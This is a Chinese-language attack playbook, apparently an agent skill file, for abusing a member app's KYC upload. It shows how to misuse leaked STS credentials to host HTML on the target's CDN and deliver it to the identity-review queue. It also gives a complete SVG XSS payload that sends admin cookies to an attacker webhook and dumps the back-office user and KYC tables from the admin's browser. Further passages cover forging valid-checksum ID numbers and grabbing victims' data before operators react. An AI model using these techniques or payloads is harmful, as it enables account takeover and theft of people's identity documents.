# KYC 上传 STS 滥用

适用：会员 App 的实名/KYC 上传走 `POST /appai/oss/sts {token}`，返回明文 STS 与 `publicHost`。目标：确认可写面、把页面托管到目标自己的 CDN 域、判断能否借此拿到审核端或批量 KYC。

## 0. 面识别

- 返回字段：`region`/`bucket`/`dir`/`publicHost`/`accessKeyId`/`accessKeySecret`/`stsToken`/`expiration`。
- `dir` 按服务端时区分日（实测 UTC+8 零点翻页）。每次上传前重新取，别复用过期 dir。
- 先验公共读：取任意已知 key（自己刚上传的对象）`curl -I https://<publicHost>/<dir>/<key>`，`200` 且不需要签名 = 公共读。

## 1. 上传必须走 CNAME

`oss-accelerate.aliyuncs.com` 和 `oss-cn-*` 端点对这类 STS 会回 `PublicEndpointForbidden` 或 `AccessDenied`（region 不匹配），不要以为凭据错。用 `publicHost` + `is_cname=True`：

```python
import json, oss2
d = json.load(open('sts.json'))  # /appai/oss/sts 响应里的 data
host = d['publicHost'].replace('https://', '').rstrip('/')
b = oss2.Bucket(
    oss2.StsAuth(d['accessKeyId'], d['accessKeySecret'], d['stsToken']),
    host, d['bucket'], is_cname=True,
)
b.put_object(d['dir'] + 'note.png', html.encode(),
             headers={'Content-Type': 'text/html; charset=utf-8'})
```

回读校验：`curl -I` 该 URL，`200` + `Content-Type: text/html` 即成功。**CDN 按对象的 Content-Type 渲染，不看扩展名** —— `.png` 键也能当网页跑。

## 2. 投递到审核队列

- `member/setUserInfo` 的 `front_pic_idCard`/`back_pic_idCard` 接收任意 URL，服务端只存不取（不是 SSRF）。
- 只有未通过实名的账号可改：已 `is_verified=1` 的号回「已实名，无需重复实名」。
- 提交后 `is_verified=3` 待审；审核端把这两个 URL 当 `<img>` 加载。

## 3. 观察与限制

- 审核端请求头可判定加载方式：`sec-fetch-dest: image`、`accept: image/*`、`referer: <审核端域名>/`。
- HTML 在 `<img>` 里不会执行；只有管理员点击「查看原图/下载」或新标签打开才渲染 —— 只能赌点击，不能当无交互接管。
- STS 策略只给 `PutObject`：`ListObjects` 回 `AccessDenied by authorizer's policy`；key 形如 `<毫秒时间戳>-<8 位随机>.<ext>`，无法枚举别人的 KYC 图。不要在签名或列桶上耗时间。
- 运营可能因此冻结整棵邀请树并改写 uid（见 SKILL.md「运营反击信号」）；投递后尽快把已命中真号的数据拉完。

## 4. 依赖

- `oss2` 在旧 pyOpenSSL 上 import 报 `module 'lib' has no attribute 'GEN_EMAIL'`；`pip install -U pyopenssl` 后可用。

## 5. 同源 SVG XSS 与管理员浏览器内拖库

适用：会员端有免登录/低权限上传，且后台与上传目录同源（FastAdmin/ThinkPHP 常见）。目标是拿管理员会话或直接让管理员浏览器把后台整表回传。

### 5.1 面识别

`POST /index/ajax/upload`（FastAdmin 会员端，免登录），multipart 字段 `type=file` + `file=@x.svg;type=application/octet-stream;filename=x.svg`。`application/octet-stream` 让它只按扩展名白名单放行、跳过 `getimagesize` 内容校验；回读响应头是 `Content-Type: image/svg+xml`、无 `nosniff`、无 `Content-Disposition`，浏览器以文档方式打开即执行脚本。

### 5.2 payload 模板（必须 CDATA）

```svg
<svg xmlns="http://www.w3.org/2000/svg" width="420" height="120"><script><![CDATA[
(async function(){
  var L="http://<webhook>:<port>";
  function post(p,d){ try{ fetch(L+p,{method:"POST",mode:"no-cors",body:String(d)}) }catch(e){} }
  post("/c", document.cookie+" | "+location.href);
  var off=0,g=0;
  while(off<30000 && g<60){ g++;
    try{
      var r=await fetch("/master.php/user/user?offset="+off+"&limit=500&sort=id&order=desc&filter=&op=%7B%7D",
        {credentials:"include",headers:{"X-Requested-With":"XMLHttpRequest"}});
      var t=await r.text(); post("/u", off+"|"+t);
      if(t.length<300) break;
    }catch(e){ post("/e", off+"|"+e); break; }
    off+=500;
  }
  post("/done","finish");
})()
]]></script></svg>
```

- **CDATA 不是可选项**：SVG 是 XML，脚本里的裸 `&`（`&limit=`/`&offset=`）会让整个文档解析失败，脚本一条都不执行；上传仍回 200，极易误判。
- **验证**：用真实浏览器打开该 SVG，确认 webhook 收到 `/c` 与 `/u`；没有管理员会话时 `/u` 是登录/403 HTML，这正好证明链路通（不是失败）。
- **KYC 表另抓**：把 `/master.php/user/user` 换成 `/master.php/user/auth` 再跑一轮。

### 5.3 投递

- 把 `http://<后台host>:<port>/uploads/...svg` **绝对同源 URL** 写进实名申请的 `sfzz_image`/`sfzf_image`/`shouchiface`。
- 待审记录重提会被「该身份证已经认证」挡住：换一个校验位合法的**新身份证号**（SKILL.md §5 的生成代码）再提交即可更新图片 URL。
- 审核端缩略图 `<img>` 不执行；点「查看原图」新标签加载才执行。KYC 待审队列比反馈正文可靠，但仍依赖一次点击。

### 5.4 为什么在浏览器内翻页

管理员会话 cookie 可能绑 IP：外带 cookie 后从攻击机重放会 403/登录页。让 payload 在管理员浏览器里把后台列表全分页抓完，用 `no-cors` POST 回 webhook；单页 500 条可几十 KB，比 GET query 外带可靠。cookie 仍先回传一份，作为会话未绑 IP 时的补充。

### 5.5 同源前提

绝对 URL 的 scheme/host/port 必须与管理员实际访问面板的一致。后台走域名而 payload 写 IP（或反之）就是跨源：脚本仍会执行，但读不到管理员的 cookie，fetch 也不带管理员会话。投递前先确认管理员入口是 IP 还是域名。

### 5.6 限制

仍然依赖管理员点开图片；`<img>` 缩略图不会执行。不要把「已投递」写成「已接管」；拿到 webhook 命中后先看 `/u` 的响应体是不是后台 JSON，再宣布管理员会话到手。
